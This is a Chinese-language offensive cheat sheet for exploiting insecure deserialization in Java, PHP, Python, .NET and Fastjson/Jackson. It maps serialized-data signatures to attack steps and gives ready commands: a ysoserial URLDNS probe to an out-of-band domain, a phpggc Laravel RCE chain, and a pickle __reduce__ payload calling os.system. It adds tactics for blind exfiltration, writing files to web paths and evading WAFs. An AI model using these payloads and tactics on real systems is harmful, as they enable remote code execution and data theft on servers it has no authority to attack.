## 决策表

| 特征 | 语言 / 形态 | 先做什么 |
| --- | --- | --- |
| `rO0AB` / `aced0005` | Java 原生序列化 | URLDNS 探针 → gadget 链 |
| `O:4:"…"` / `a:N:{` | PHP serialize | 找 POP 链或 Phar 触发点 |
| Base64 后 `\x80` / `cos\n` | Python pickle | `__reduce__` 回显 / 写文件 |
| `H4sIAAAA` | gzip+base64（Java 常见） | 解压后再判 |
| `__VIEWSTATE` | .NET ViewState | 找 machineKey / 已知密钥 |
| `{"@type":…}` / `["类名",{}]` | Fastjson / Jackson | 版本 → payload |

## 最小可执行串

```bash
# Java：先确认能出网（无损）
java -jar ysoserial.jar URLDNS "http://OAST_DOMAIN/x" | base64 -w0

# PHP：生成 POP 链
phpggc -b Laravel/RCE1 system id

# Python：pickle 回显
python - <<'PY'
import pickle, base64, os
class P:
    def __reduce__(self): return (os.system, ("id",))
print(base64.b64encode(pickle.dumps(P(), protocol=2)).decode())
PY
```

## 判据

- `hit`：OAST 收到 DNS/HTTP 回连（证明反序列化执行），或命令输出进入响应
- 盲利用：回连只证明执行；数据用外带或写 Web 可访问路径
- 假点：只是 base64 编码的普通 JSON；服务端未反序列化（改字段无反应）
- RCE 与"链可用"分开写：链跑通但被 WAF/版本拦，仍是 `unverified`

## 失败分支

| 现象 | 下一步 |
| --- | --- |
| URLDNS 无回连 | 入口可能不解序列化，或类过滤；换入口（Cookie/Header/文件） |
| 链执行但无回显 | 写文件到 Web 路径、OAST 外带、延时盲判 |
| 版本不匹配 | 按依赖版本换 gadget（CommonsCollections / Beanutils / Spring） |
| 被 WAF 拦 | 分块、压缩、编码、换 Content-Type；记录拦截特征 |
